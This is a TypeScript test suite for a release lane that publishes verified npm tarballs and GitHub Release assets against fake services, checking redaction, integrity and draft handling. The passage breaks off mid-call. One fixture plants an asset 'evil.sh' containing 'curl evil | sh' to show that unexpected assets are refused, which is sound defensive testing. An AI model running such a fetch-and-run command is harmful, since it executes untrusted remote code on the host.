import { afterAll, afterEach, beforeEach, describe, expect, test } from "bun:test";
import { createHash } from "node:crypto";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { eq } from "drizzle-orm";
import { tarDirectory } from "@turntable/act-runner";
import type { SafeFetch } from "@turntable/net";
import {
  chainedAudit,
  clearFreeze,
  createReleaseRequest,
  getReleaseRequest,
  setFreeze,
  type Db,
} from "../src/db";
import * as s from "../src/db/schema";
import { resetFailureThrottle } from "../src/audit/failures";
import { AttestationStore } from "../src/release/attest";
import { ReleaseLane, type ReleaseSigner } from "../src/release/lane";
import { integrityOf } from "../src/release/publish/npm";
import { tarEntry } from "../src/release/publish/tar";
import type { PublishCredentials, PublishWiring } from "../src/release/publish/types";
import { putStoredSetting } from "../src/db/repos/settings";
import { seedWorld, type Tenant } from "./ops-helpers";
import { opsHarness } from "./release-config-helpers";

const SHA = "a".repeat(40);
const TOKEN_NPM = ["npm", "publish", "token", "5f2c91"].join("_");
const TOKEN_GH = ["gh", "write", "token", "8a41e0"].join("_");
const sha256 = (b: Uint8Array | string): string => createHash("sha256").update(b).digest("hex");

const tmp = mkdtempSync(join(tmpdir(), "ls-publish-"));
afterAll(() => rmSync(tmp, { recursive: true, force: true }));

/** An `npm pack` stand-in: a gzipped tar with package/package.json. */
async function tarball(pkg: Record<string, unknown>): Promise<Uint8Array> {
  const d = mkdtempSync(join(tmp, "pkg-"));
  mkdirSync(join(d, "package"));
  writeFileSync(join(d, "package", "package.json"), JSON.stringify(pkg));
  writeFileSync(join(d, "package", "index.js"), "module.exports = 1;\n");
  return tarDirectory(d, ["package"]);
}

let db: Db;
let a: Tenant;
let attest: AttestationStore;
let blobs: Map<string, Uint8Array>;
let signed = 0;
let onSign: () => Promise<void> | void = () => {};
let secretCalls: { name: string; destination: string; tag: string }[];
let secretsAvailable = true;
let githubAvailable = true;

/** A statement naming the subjects, so a kept one can be checked against what is verified now. */
const payloadFor = (subjects: readonly { name: string; sha256: string }[]): string =>
  Buffer.from(
    JSON.stringify({
      subject: subjects.map((x) => ({ name: x.name, digest: { sha256: x.sha256 } })),
    }),
  ).toString("base64");

const signer: ReleaseSigner = {
  async signRelease(_scope, req) {
    signed += 1;
    await onSign();
    return {
      ok: true,
      envelope: {
        payloadType: "application/vnd.in-toto+json",
        payload: payloadFor(req.verified.subjects),
        signatures: [{ keyid: "k1", sig: "eQ==" }],
      },
      keyid: "k1",
      subjects: req.verified.subjects.map((x) => ({ ...x })),
    };
  },
};

const credentials: PublishCredentials = {
  async secret(_scope, name, destination, tag) {
    secretCalls.push({ name, destination, tag });
    return secretsAvailable ? TOKEN_NPM : undefined;
  },
  async githubToken() {
    return githubAvailable ? TOKEN_GH : undefined;
  },
};

// ---- a fake npm registry and a fake GitHub, as SafeFetch ----
interface Req {
  method: string;
  url: string;
  auth: string;
  body: string;
}
let reqs: Req[];
let npmVersions: Map<string, string>; // version -> integrity ("" = absent)
let npmPutStatus: number;
let npmGetStatus: number;
let npmPutBody: unknown;
/** After a 202: the version shows up with this integrity once GET number `after` is made. */
let npmLate: { after: number; integrity: string } | undefined;
let npmGets: number;
let gh: {
  release:
    | {
        id: number;
        draft: boolean;
        /** The tag the release was made for; v1.0.0 when a test sets a release directly. */
        tag?: string;
        body?: string | null;
        assets: Map<number, { name: string; bytes: Uint8Array }>;
      }
    | undefined;
  nextId: number;
  uploadStatus: number;
  corruptUploads: boolean;
  patchStatus: number;
  /** CHANGELOG.md at the tagged commit; undefined = the file is absent. */
  changelog?: string | undefined;
};

const reply = (status: number, body: unknown = {}): Response =>
  status === 204 ? new Response(null, { status }) : Response.json(body, { status });

const fakeFetch: SafeFetch = async (input, init) => {
  const url = String(input);
  const method = init?.method ?? "GET";
  const headers = new Headers(init?.headers);
  const rawBody = init?.body;
  const bodyText =
    typeof rawBody === "string"
      ? rawBody
      : rawBody
        ? `<${(rawBody as Uint8Array).length} bytes>`
        : "";
  reqs.push({ method, url, auth: headers.get("authorization") ?? "", body: bodyText });
  const u = new URL(url);

  if (u.hostname === "registry.test") {
    if (method === "GET") {
      npmGets += 1;
      if (npmLate && npmGets >= npmLate.after) npmVersions.set("1.0.0", npmLate.integrity);
      if (npmGetStatus !== 200) return reply(npmGetStatus);
      const versions = Object.fromEntries(
        [...npmVersions].filter(([, i]) => i).map(([v, i]) => [v, { dist: { integrity: i } }]),
      );
      return Object.keys(versions).length === 0 ? reply(404) : reply(200, { versions });
    }
    if (method === "PUT") {
      if (npmPutStatus === 200 || npmPutStatus === 201) {
        const doc = JSON.parse(bodyText) as {
          versions: Record<string, { dist: { integrity: string } }>;
        };
        for (const [v, m] of Object.entries(doc.versions)) npmVersions.set(v, m.dist.integrity);
      }
      return reply(npmPutStatus, npmPutBody);
    }
  }
  if (u.hostname === "api.gh.test" && u.pathname === "/repos/acme/web/contents/CHANGELOG.md") {
    return gh.changelog === undefined ? reply(404) : new Response(gh.changelog, { status: 200 });
  }
  if (u.hostname === "api.gh.test" || u.hostname === "up.gh.test") {
    const m =
      /^\/repos\/[^/]+\/[^/]+\/releases(?:\/tags\/([^/]+)|\/assets\/(\d+)|\/(\d+)\/assets|\/(\d+))?$/.exec(
        u.pathname,
      );
    if (!m) return reply(404);
    const [, tagName, assetId, uploadFor, relId] = m;
    // Like GitHub: a draft is never returned by tag (it is not attached to the tag until it is
    // published), only by id or in the repo's release list.
    const view = (r: NonNullable<typeof gh.release>) => ({
      id: r.id,
      draft: r.draft,
      tag_name: r.tag ?? "v1.0.0",
      body: r.body ?? null,
      assets: [...r.assets].map(([id, x]) => ({ id, name: x.name })),
    });
    if (method === "GET" && tagName) {
      if (!gh.release || gh.release.draft || (gh.release.tag ?? "v1.0.0") !== tagName)
        return reply(404);
      return reply(200, view(gh.release));
    }
    if (method === "GET" && !assetId && !uploadFor && !relId) {
      return reply(200, gh.release && u.searchParams.get("page") !== "2" ? [view(gh.release)] : []);
    }
    if (method === "GET" && relId && !assetId && !uploadFor) {
      return gh.release && gh.release.id === Number(relId)
        ? reply(200, view(gh.release))
        : reply(404);
    }
    if (method === "POST" && !tagName && !assetId && !uploadFor && !relId) {
      const b = JSON.parse(bodyText) as { draft: boolean; tag_name: string; body?: string };
      gh.release = {
        id: ++gh.nextId,
        draft: b.draft,
        tag: b.tag_name,
        body: b.body ?? null,
        assets: new Map(),
      };
      return reply(201, { id: gh.release.id, draft: gh.release.draft, assets: [] });
    }
    if (method === "POST" && uploadFor) {
      if (gh.uploadStatus !== 201) return reply(gh.uploadStatus);
      const bytes = rawBody as Uint8Array;
      const stored = gh.corruptUploads ? new Uint8Array([...bytes.slice(0, -1), 0]) : bytes;
      gh.release!.assets.set(++gh.nextId, { name: u.searchParams.get("name")!, bytes: stored });
      return reply(201, {});
    }
    if (method === "GET" && assetId) {
      const x = gh.release?.assets.get(Number(assetId));
      return x ? new Response(x.bytes, { status: 200 }) : reply(404);
    }
    if (method === "DELETE" && assetId) {
      gh.release?.assets.delete(Number(assetId));
      return reply(204);
    }
    if (method === "PATCH" && relId) {
      if (gh.patchStatus !== 200) return reply(gh.patchStatus);
      const p = JSON.parse(bodyText) as { draft?: boolean; body?: string };
      if (p.draft !== undefined) gh.release!.draft = p.draft;
      if (p.body !== undefined) gh.release!.body = p.body;
      return reply(200, {});
    }
  }
  return reply(404);
};

const wiring = (over: Partial<PublishWiring> = {}): PublishWiring => ({
  credentials,
  fetch: fakeFetch,
  npmRegistry: "https://registry.test",
  npmPoll: { timeoutMs: 60_000, sleep: async () => {} },
  githubApi: "https://api.gh.test",
  githubUploads: "https://up.gh.test",
  ...over,
});

let lane: ReleaseLane;
const makeLane = (w: PublishWiring | null = wiring()) =>
  new ReleaseLane({
    db,
    forge: { tagCommit: async () => ({ found: true, sha: SHA }) },
    bytes: { read: async (_run, name) => blobs.get(name) },
    records: {
      async recorded(_scope, _run, names) {
        return names.flatMap((n) =>
          blobs.has(n) ? [{ name: n, sha256: sha256(blobs.get(n)!) }] : [],
        );
      },
    },
    attest,
    signer,
    ...(w ? { publish: w } : {}),
    owner: "lane-1",
    now: () => 1_800_000_000_000,
  });

const PKG = { name: "@acme/web", version: "1.0.0", description: "a package" };
let npmTar: Uint8Array;

beforeEach(async () => {
  ({ db, a } = await seedWorld());
  resetFailureThrottle();
  npmTar = await tarball(PKG);
  blobs = new Map<string, Uint8Array>([
    ["web-1.0.0.tgz", npmTar],
    ["cli-linux", new TextEncoder().encode("linux binary")],
    ["cli-darwin", new TextEncoder().encode("darwin binary")],
  ]);
  signed = 0;
  onSign = () => {};
  secretCalls = [];
  secretsAvailable = true;
  githubAvailable = true;
  reqs = [];
  npmVersions = new Map();
  npmPutStatus = 201;
  npmGetStatus = 200;
  npmPutBody = {};
  npmLate = undefined;
  npmGets = 0;
  gh = {
    release: undefined,
    nextId: 100,
    uploadStatus: 201,
    corruptUploads: false,
    patchStatus: 200,
  };
  attest = new AttestationStore(":memory:");
  attest.pinRepo(a.orgId, a.projectId, "acme/web", 0);
  lane = makeLane();
  await db.orm
    .update(s.runs)
    .set({ repo: "acme/web", ref: "refs/tags/v1.0.0", sha: SHA, status: "success" })
    .where(eq(s.runs.id, a.runId));
});
afterEach(async () => {
  await clearFreeze(db, a.scope).catch(() => {});
  attest.close();
});

const NPM = {
  kind: "npm" as const,
  mode: "strict" as const,
  package: "@acme/web",
  artifact: "web-1.0.0.tgz",
  tag: "latest",
  access: "public" as const,
  secret: "NPM_TOKEN",
};
const GH = {
  kind: "github-release" as const,
  mode: "strict" as const,
  assets: ["cli-linux", "cli-darwin"],
  provenanceAsset: "provenance.intoto.json" as string | null,
};
const declare = (key: string, t: typeof NPM | typeof GH): void =>
  attest.setPublishTarget(a.orgId, a.projectId, key, t, 0);

async function run(
  artifacts = ["web-1.0.0.tgz", "cli-linux", "cli-darwin"],
  tag = "v1.0.0",
  notes?: string,
) {
  const r = await createReleaseRequest(db, a.scope, {
    runId: a.runId,
    tag,
    artifacts,
    ...(notes !== undefined ? { notes } : {}),
    requestedBy: "test",
  });
  expect(await lane.processNext()).toBe(true);
  const row = (await getReleaseRequest(db, a.scope, r.id))!;
  const published =
    (
      JSON.parse(row.result ?? "{}") as {
        published?: { target: string; state: string; reason?: string; detail?: string }[];
      }
    ).published ?? [];
  return { row, published };
}
const registryCalls = () => reqs.filter((r) => r.url.includes("registry.test"));
const ghCalls = () => reqs.filter((r) => r.url.includes("gh.test"));
const audits = async () =>
  (await chainedAudit(db, a.orgId, 0, 500)).filter((r) => r.op === "release_lane");

describe("npm: the lane publishes the tarball it verified", () => {
  test("the request is what npm publish would send, built from the verified bytes, with the lane's token", async () => {
    declare("npm", NPM);
    const { row, published } = await run();
    expect(row.status).toBe("signed");
    expect(published).toMatchObject([{ target: "npm", state: "published" }]);
    const put = registryCalls().find((r) => r.method === "PUT")!;
    expect(put.url).toBe("https://registry.test/@acme%2Fweb");
    expect(put.auth).toBe(`Bearer ${TOKEN_NPM}`);
    const doc = JSON.parse(put.body) as Record<string, any>;
    expect(doc.name).toBe("@acme/web");
    expect(doc["dist-tags"]).toEqual({ latest: "1.0.0" });
    expect(doc.access).toBe("public");
    const v = doc.versions["1.0.0"];
    expect(v.dist.integrity).toBe(integrityOf(npmTar));
    expect(v.dist.shasum).toBe(createHash("sha1").update(npmTar).digest("hex"));
    const att = doc._attachments["@acme/web-1.0.0.tgz"];
    expect(Buffer.from(att.data, "base64").equals(Buffer.from(npmTar))).toBe(true);
    // the secret was asked for by name, for the registry host, for this tag
    expect(secretCalls).toEqual([
      { name: "NPM_TOKEN", destination: "registry.test", tag: "v1.0.0" },
    ]);
  });

  test("the token is nowhere in what is stored or audited", async () => {
    declare("npm", NPM);
    const { row } = await run();
    const everything = JSON.stringify({ row, audit: await chainedAudit(db, a.orgId, 0, 500) });
    expect(everything).not.toContain(TOKEN_NPM);
    expect((await audits()).map((r) => r.outcome)).toContain("publish:npm:published");
  });

  test("a version that exists with the same bytes is already published: no PUT; with other bytes, a refusal", async () => {
    declare("npm", NPM);
    npmVersions.set("1.0.0", integrityOf(npmTar));
    const same = await run();
    expect(same.published).toMatchObject([{ target: "npm", state: "already" }]);
    expect(registryCalls().some((r) => r.method === "PUT")).toBe(false);

    attest.setPublishState(
      { orgId: a.orgId, projectId: a.projectId, repo: "acme/web", tag: "v1.0.0" },
      "npm",
      "failed",
      null,
      0,
    );
    npmVersions.set("1.0.0", "sha512-someone-elses-bytes");
    // a different tag keeps the attested digests of this one apart, so ask again under the same tag
    const other = await run();
    expect(other.published[0]).toMatchObject({ state: "refused", reason: "republish_mismatch" });
    expect(registryCalls().some((r) => r.method === "PUT")).toBe(false);
  });

  test("a 202 then the version appearing with the attested integrity is published", async () => {
    declare("npm", NPM);
    npmPutStatus = 202;
    npmLate = { after: 3, integrity: integrityOf(npmTar) };
    const { published } = await run();
    expect(published).toMatchObject([{ target: "npm", state: "published" }]);
    expect(registryCalls().filter((r) => r.method === "PUT")).toHaveLength(1);
    expect((await audits()).map((r) => r.outcome)).toContain("publish:npm:published");
  });

  test("a 202 then a different integrity is refused as republish_mismatch", async () => {
    declare("npm", NPM);
    npmPutStatus = 202;
    npmLate = { after: 3, integrity: "sha512-someone-elses-bytes" };
    const { published } = await run();
    expect(published[0]).toMatchObject({ state: "refused", reason: "republish_mismatch" });
  });

  test("a 202 with no version in the window is pending, and a retry resolves it", async () => {
    declare("npm", NPM);
    npmPutStatus = 202;
    const first = await run();
    expect(first.published[0]).toMatchObject({ state: "pending", reason: "npm_pending" });
    // the registry finished meanwhile; a retried request reads the packument
    npmVersions.set("1.0.0", integrityOf(npmTar));
    const puts = registryCalls().filter((r) => r.method === "PUT").length;
    const retry = await run();
    expect(retry.published[0]).toMatchObject({ state: "already" });
    expect(registryCalls().filter((r) => r.method === "PUT")).toHaveLength(puts);
  });

  test("a token crossing the 500 byte cut is not leaked as a prefix", async () => {
    declare("npm", NPM);
    npmPutStatus = 403;
    npmPutBody = { error: `${"y".repeat(480)}${TOKEN_NPM}` };
    const { published } = await run();
    const d = published[0]!.detail!;
    expect(d).not.toContain(TOKEN_NPM.slice(0, 8));
  });

  test("a refusal keeps a redacted excerpt of the registry body", async () => {
    declare("npm", NPM);
    npmPutStatus = 403;
    npmPutBody = { error: `forbidden for ${TOKEN_NPM} ${"x".repeat(900)}` };
    const { published } = await run();
    expect(published[0]).toMatchObject({ state: "failed", reason: "http_403" });
    const d = published[0]!.detail!;
    expect(d).toContain("forbidden");
    expect(d).not.toContain(TOKEN_NPM);
    expect(d.length).toBeLessThan(600);
  });

  test.each([
    ["the tarball is another package", { ...PKG, name: "@acme/other" }, "package_mismatch"],
    ["the version is not the tag's", { ...PKG, version: "1.0.1" }, "version_tag_mismatch"],
    ["the package is private", { ...PKG, private: true }, "private_package"],
    ["the version is not semver", { ...PKG, version: "latest" }, "bad_version"],
  ])("refused before any request when %s", async (_why, pkg, reason) => {
    const t = await tarball(pkg);
    blobs.set("web-1.0.0.tgz", t);
    declare("npm", NPM);
    const { published } = await run();
    expect(published[0]).toMatchObject({ target: "npm", state: "refused", reason });
    expect(reqs).toEqual([]);
  });

  test("an artifact that is not an npm tarball is refused", async () => {
    blobs.set("web-1.0.0.tgz", new TextEncoder().encode("not a tarball"));
    declare("npm", NPM);
    const { published } = await run();
    expect(published[0]).toMatchObject({ state: "refused", reason: "not_an_npm_tarball" });
    expect(reqs).toEqual([]);
  });

  test("bytes that change between the lane's check and the publish are refused", async () => {
    declare("npm", NPM);
    let reads = 0;
    lane = new ReleaseLane({
      db,
      forge: { tagCommit: async () => ({ found: true, sha: SHA }) },
      bytes: {
        read: async (_run, name) => {
          const b = blobs.get(name)!;
          if (name !== "web-1.0.0.tgz") return b;
          reads += 1;
          // the first read verifies; any later one (the publisher's) sees other bytes
          return reads > 1 ? await tarball({ ...PKG, description: "swapped" }) : b;
        },
      },
      records: {
        async recorded(_s, _r, names) {
          return names.map((n) => ({ name: n, sha256: sha256(blobs.get(n)!) }));
        },
      },
      attest,
      signer,
      publish: wiring(),
      owner: "lane-1",
      now: () => 1_800_000_000_000,
    });
    const { published } = await run(["web-1.0.0.tgz"]);
    expect(published[0]).toMatchObject({ state: "refused", reason: "digest_mismatch" });
    expect(reqs).toEqual([]);
  });

  test("a registry error is a failed target; asking again resumes and publishes", async () => {
    declare("npm", NPM);
    npmPutStatus = 403;
    const first = await run();
    expect(first.row.status).toBe("signed");
    expect(first.published[0]).toMatchObject({ state: "failed", reason: "http_403" });
    npmPutStatus = 201;
    const second = await run();
    expect(second.published[0]).toMatchObject({ state: "published" });
  });

  test("a 409 from a concurrent publish of the same bytes is already published", async () => {
    declare("npm", NPM);
    npmPutStatus = 409;
    const origPut = npmVersions;
    void origPut;
    const f: SafeFetch = async (input, init) => {
      const res = await fakeFetch(input, init);
      // after the 409 the version is there, with our bytes
      if ((init?.method ?? "GET") === "PUT") npmVersions.set("1.0.0", integrityOf(npmTar));
      return res;
    };
    lane = makeLane(wiring({ fetch: f }));
    const { published } = await run();
    expect(published[0]).toMatchObject({ state: "already" });
  });

  test("a secret the vault will not give fails the target, and the registry is never asked", async () => {
    declare("npm", NPM);
    secretsAvailable = false;
    const { published } = await run();
    expect(published[0]).toMatchObject({ state: "failed", reason: "credential_unavailable" });
    expect(reqs).toEqual([]);
  });

  test("a target naming an artifact the request did not ask for is refused", async () => {
    declare("npm", NPM);
    const { published } = await run(["cli-linux"]);
    expect(published[0]).toMatchObject({ state: "refused", reason: "artifact_not_requested" });
    expect(reqs).toEqual([]);
  });

  test("a target that finished is not repeated by a second request for the tag", async () => {
    declare("npm", NPM);
    await run();
    const before = reqs.length;
    const again = await run();
    expect(again.published[0]).toMatchObject({ state: "already", reason: "recorded" });
    expect(reqs.length).toBe(before);
  });
});

describe("GitHub Releases: draft, upload, verify, then publish", () => {
  test("creates a draft, attaches the verified bytes and the provenance, verifies, publishes", async () => {
    declare("release", GH);
    const { published } = await run();
    expect(published).toMatchObject([{ target: "release", state: "published" }]);
    const calls = ghCalls().map((r) => `${r.method} ${new URL(r.url).pathname}`);
    expect(
      calls.filter((c) => c.startsWith("POST /repos/acme/web/releases")).length,
    ).toBeGreaterThan(0);
    const created = ghCalls().find((r) => r.method === "POST" && r.url.endsWith("/releases"))!;
    expect(JSON.parse(created.body)).toMatchObject({
      tag_name: "v1.0.0",
      draft: true,
      prerelease: false,
    });
    // the draft is published only after every asset was read back
    const patchAt = calls.findIndex((c) => c.startsWith("PATCH"));
    const lastDownload = calls
      .map((c, i) => (c.includes("/releases/assets/") ? i : -1))
      .filter((i) => i >= 0)
      .at(-1)!;
    expect(patchAt).toBeGreaterThan(lastDownload);
    expect(gh.release!.draft).toBe(false);
    const held = new Map([...gh.release!.assets.values()].map((x) => [x.name, x.bytes]));
    expect([...held.keys()].sort()).toEqual(["cli-darwin", "cli-linux", "provenance.intoto.json"]);
    expect(new TextDecoder().decode(held.get("cli-linux")!)).toBe("linux binary");
    // the write credential travelled only to GitHub's hosts, as the lane's own
    for (const r of ghCalls()) expect(r.auth).toBe(`Bearer ${TOKEN_GH}`);
  });

  test("a prerelease tag makes a prerelease", async () => {
    declare("release", GH);
    await createReleaseRequest(db, a.scope, {
      runId: a.runId,
      tag: "v1.0.0-alpha.1",
      artifacts: ["cli-linux", "cli-darwin"],
      requestedBy: "t",
    });
    await db.orm
      .update(s.runs)
      .set({ ref: "refs/tags/v1.0.0-alpha.1" })
      .where(eq(s.runs.id, a.runId));
    expect(await lane.processNext()).toBe(true);
    const created = ghCalls().find((r) => r.method === "POST" && r.url.endsWith("/releases"))!;
    expect(JSON.parse(created.body).prerelease).toBe(true);
  });

  test("a published release that matches is left alone; one that differs is refused and never modified", async () => {
    declare("release", GH);
    gh.release = {
      id: 7,
      draft: false,
      assets: new Map([
        [1, { name: "cli-linux", bytes: new TextEncoder().encode("linux binary") }],
        [2, { name: "cli-darwin", bytes: new TextEncoder().encode("darwin binary") }],
        [
          3,
          {
            name: "provenance.intoto.json",
            bytes: new TextEncoder().encode(
              JSON.stringify({
                payloadType: "application/vnd.in-toto+json",
                payload: payloadFor(
                  [...blobs].map(([name, bytes]) => ({ name, sha256: sha256(bytes) })),
                ),
                signatures: [{ keyid: "k1", sig: "eQ==" }],
              }),
            ),
          },
        ],
      ]),
    };
    const same = await run();
    expect(same.published[0]).toMatchObject({ state: "already" });
    expect(ghCalls().every((r) => r.method === "GET")).toBe(true);

    gh.release.assets.set(1, { name: "cli-linux", bytes: new TextEncoder().encode("tampered") });
    attest.setPublishState(
      { orgId: a.orgId, projectId: a.projectId, repo: "acme/web", tag: "v1.0.0" },
      "release",
      "failed",
      null,
      0,
    );
    reqs = [];
    const other = await run();
    expect(other.published[0]).toMatchObject({ state: "refused", reason: "republish_mismatch" });
    expect(reqs.every((r) => r.method === "GET")).toBe(true);
  });

  test("a draft that already holds a matching asset keeps it, and one holding other bytes has it replaced", async () => {
    declare("release", GH);
    gh.release = {
      id: 7,
      draft: true,
      assets: new Map([
        [1, { name: "cli-linux", bytes: new TextEncoder().encode("linux binary") }],
        [2, { name: "cli-darwin", bytes: new TextEncoder().encode("stale") }],
      ]),
    };
    const { published } = await run();
    expect(published[0]).toMatchObject({ state: "published" });
    const uploads = ghCalls().filter((r) => r.method === "POST" && r.url.includes("up.gh.test"));
    expect(uploads.map((r) => new URL(r.url).searchParams.get("name")).sort()).toEqual([
      "cli-darwin",
      "provenance.intoto.json",
    ]);
    expect(ghCalls().filter((r) => r.method === "DELETE")).toHaveLength(1);
    expect(gh.release!.draft).toBe(false);
  });

  test("an asset the job attached on top is never published: the draft is left and the extra is audited", async () => {
    declare("release", GH);
    gh.release = {
      id: 7,
      draft: true,
      assets: new Map([
        [1, { name: "cli-linux", bytes: new TextEncoder().encode("linux binary") }],
        [2, { name: "evil.sh", bytes: new TextEncoder().encode("curl evil | sh") }],
      ]),
    };
    const { published } = await run();
    expect(published[0]).toMatchObject({ state: "refused", reason: "unexpected_assets" });
    expect(published[0]!.detail).toContain("evil.sh");
    expect(ghCalls().some((r) => r.method === "PATCH")).toBe(false);
    expect(gh.release!.draft).toBe(true);
    expect(gh.release!.assets.has(2)).toBe(true);
    const row = (await audits()).find(
      (r) => r.outcome === "publish:release:refused:unexpected_assets",
    );
    expect(row).toBeDefined();
    expect(row!.input).toContain("evil.sh");
  });

  test("a published release with an extra asset is not the release that was asked for", async () => {
    declare("release", { ...GH, provenanceAsset: null });
    gh.release = {
      id: 7,
      draft: false,
      assets: new Map([
        [1, { name: "cli-linux", bytes: new TextEncoder().encode("linux binary") }],
        [2, { name: "cli-darwin", bytes: new TextEncoder().encode("darwin binary") }],
        [3, { name: "extra.bin", bytes: new TextEncoder().encode("x") }],
      ]),
    };
    const { published } = await run();
    expect(published[0]).toMatchObject({ state: "refused", reason: "republish_mismatch" });
    expect(published[0]!.detail).toContain("extra.bin unexpected");
    expect(ghCalls().every((r) => r.method === "GET")).toBe(true);
  });

  test("if GitHub does not hold what was uploaded, the draft is never published", async () => {
    declare("release", GH);
    gh.corruptUploads = true;
    const { published } = await run();
    expect(published[0]).toMatchObject({ state: "refused", reason: "verify_failed" });
    expect(ghCalls().some((r) => r.method === "PATCH")).toBe(false);
    expect(gh.release!.draft).toBe(true);
  });

  test("an upload or publish failure is a failed target and the release stays a draft", async () => {
    declare("release", GH);
    gh.uploadStatus = 500;
    expect((await run()).published[0]).toMatchObject({ state: "failed", reason: "http_500" });
    expect(gh.release!.draft).toBe(true);
    gh.uploadStatus = 201;
    gh.patchStatus = 422;
    expect((await run()).published[0]).toMatchObject({ state: "failed", reason: "http_422" });
    expect(gh.release!.draft).toBe(true);
    gh.patchStatus = 200;
    expect((await run()).published[0]).toMatchObject({ state: "published" });
  });

  test("a strict release against a fake that hides drafts by tag goes draft, upload, verify, published, then npm", async () => {
    declare("release", GH);
    declare("npm", NPM);
    const { published } = await run();
    expect(published).toMatchObject([
      { target: "release", state: "published" },
      { target: "npm", state: "published" },
    ]);
    const calls = ghCalls().map((r) => `${r.method} ${new URL(r.url).pathname}`);
    // the draft is read back by id, never by tag
    expect(calls).toContain(`GET /repos/acme/web/releases/${gh.release!.id}`);
    expect(calls.filter((c) => c.startsWith("POST /repos/acme/web/releases"))[0]).toBe(
      "POST /repos/acme/web/releases",
    );
    expect(gh.release!.draft).toBe(false);
  });

  test("a draft left by an earlier failed try is found by listing and resumed, not duplicated", async () => {
    declare("release", GH);
    declare("npm", NPM);
    gh.uploadStatus = 500;
    expect((await run()).published[0]).toMatchObject({ state: "failed", reason: "http_500" });
    const draftId = gh.release!.id;
    expect(gh.release!.draft).toBe(true);
    gh.uploadStatus = 201;
    reqs = [];
    const before = signed;
    const { published } = await run();
    expect(published).toMatchObject([
      { target: "release", state: "published" },
      { target: "npm", state: "published" },
    ]);
    expect(gh.release!.id).toBe(draftId);
    // no second release was created
    expect(ghCalls().some((r) => r.method === "POST" && r.url.endsWith("/releases"))).toBe(false);
    // the retry reused the signed statement: the signer (and its approval) was not asked again
    expect(signed).toBe(before);
  });

  test("with provenance off, no provenance asset is attached; no GitHub credential fails the target", async () => {
    declare("release", { ...GH, provenanceAsset: null });
    await run();
    expect([...gh.release!.assets.values()].map((x) => x.name).sort()).toEqual([
      "cli-darwin",
      "cli-linux",
    ]);
    gh.release = undefined;
    githubAvailable = false;
    attest.setPublishState(
      { orgId: a.orgId, projectId: a.projectId, repo: "acme/web", tag: "v1.0.0" },
      "release",
      "failed",
      null,
      0,
    );
    reqs = [];
    expect((await run()).published[0]).toMatchObject({
      state: "failed",
      reason: "credential_unavailable",
    });
    expect(reqs).toEqual([]);
  });
});

describe("release notes (#1109)", () => {
  const setSource = (v: string) =>
    putStoredSetting(
      db,
      { kind: "project", id: a.scope.projectId, orgId: a.scope.orgId },
      "release_notes_source",
      v,
      "t",
      1,
    );
  const release = (over: Partial<NonNullable<typeof gh.release>> = {}) => {
    gh.release = { id: 7, draft: true, tag: "v1.0.0", body: null, assets: new Map(), ...over };
  };
  const NOTES = "## What changed\n\n- a fix\n";

  test("a request's notes become the body of the new draft, and its facts carry the source and sha256 only", async () => {
    declare("release", GH);
    const { published, row } = await run(undefined, "v1.0.0", NOTES);
    expect(published[0]).toMatchObject({ state: "published" });
    expect(gh.release!.body).toBe(NOTES);
    const created = ghCalls().find((r) => r.method === "POST" && r.url.endsWith("/releases"))!;
    expect(JSON.parse(created.body).body).toBe(NOTES);
    const res = JSON.parse(row.result!) as { published: { facts?: Record<string, unknown> }[] };
    expect(res.published[0]!.facts).toMatchObject({
      notes: "request",
      notes_sha256: sha256(NOTES),
    });
    const text = JSON.stringify(await audits()) + row.result! + (row.facts ?? "");
    expect(text).not.toContain("a fix");
  });

  test("no notes: no body is sent and the fact says none", async () => {
    declare("release", GH);
    const { row } = await run();
    const created = ghCalls().find((r) => r.method === "POST" && r.url.endsWith("/releases"))!;
    expect("body" in JSON.parse(created.body)).toBe(false);
    const res = JSON.parse(row.result!) as { published: { facts?: Record<string, unknown> }[] };
    expect(res.published[0]!.facts).toMatchObject({ notes: "none" });
    expect(res.published[0]!.facts).not.toHaveProperty("notes_sha256");
  });

  test("source none ignores the request's notes", async () => {
    declare("release", GH);
    await setSource("none");
    await run(undefined, "v1.0.0", NOTES);
    expect(gh.release!.body).toBeNull();
  });

  test("an existing draft with an empty body gets the notes; one with a body keeps it", async () => {
    declare("release", GH);
    release({ body: "" });
    await run(undefined, "v1.0.0", NOTES);
    expect(gh.release!.body).toBe(NOTES);
    expect(gh.release!.draft).toBe(false);

    release({ id: 8, body: "edited by a person" });
    attest.setPublishState(
      { orgId: a.orgId, projectId: a.projectId, repo: "acme/web", tag: "v1.0.0" },
      "release",
      "failed",
      null,
      0,
    );
    await run(undefined, "v1.0.0", NOTES);
    expect(gh.release!.body).toBe("edited by a person");
    expect(gh.release!.draft).toBe(false);
  });

  test("a published release is never patched for notes", async () => {
    declare("release", GH);
    release({ draft: false, body: "" });
    const out = await run(undefined, "v1.0.0", NOTES);
    expect(out.published[0]).toMatchObject({ state: "refused" });
    expect(ghCalls().every((r) => r.method === "GET")).toBe(true);
    expect(gh.release!.body).toBe("");
  });

  describe("changelog source", () => {
    const CHANGELOG =
      "# Changelog\n\n## v1.0.0 (2026-12-15)\n\n- first\n- second\n\n### Fixed\n\n- x\n\n## v0.9.0\n\n- old\n";

    test("the section of the tag is the body, without its heading and up to the next ## heading", async () => {
      declare("release", GH);
      await setSource("changelog");
      gh.changelog = CHANGELOG;
      const { row } = await run();
      expect(gh.release!.body).toBe("- first\n- second\n\n### Fixed\n\n- x");
      const res = JSON.parse(row.result!) as { published: { facts?: Record<string, unknown> }[] };
      expect(res.published[0]!.facts).toMatchObject({ notes: "changelog" });
    });

    test("the request's notes win over the changelog", async () => {
      declare("release", GH);
      await setSource("changelog");
      gh.changelog = CHANGELOG;
      await run(undefined, "v1.0.0", NOTES);
      expect(gh.release!.body).toBe(NOTES);
    });

    test("a heading without the v matches, and a section at the end of the file runs to the end", async () => {
      declare("release", GH);
      await setSource("changelog");
      gh.changelog = "## 1.0.0\n\nlast one\nlines\n";
      await run();
      expect(gh.release!.body).toBe("last one\nlines");
    });

    test("a missing section or file still publishes, with the fact changelog_section_missing", async () => {
      declare("release", GH);
      await setSource("changelog");
      gh.changelog = "## v2.0.0\n\nother\n";
      const one = await run();
      expect(one.published[0]).toMatchObject({ state: "published" });
      expect(gh.release!.body).toBeNull();
      const res = JSON.parse(one.row.result!) as {
        published: { facts?: Record<string, unknown> }[];
      };
      expect(res.published[0]!.facts).toMatchObject({ notes: "changelog_section_missing" });

      gh.release = undefined;
      gh.changelog = undefined;
      attest.setPublishState(
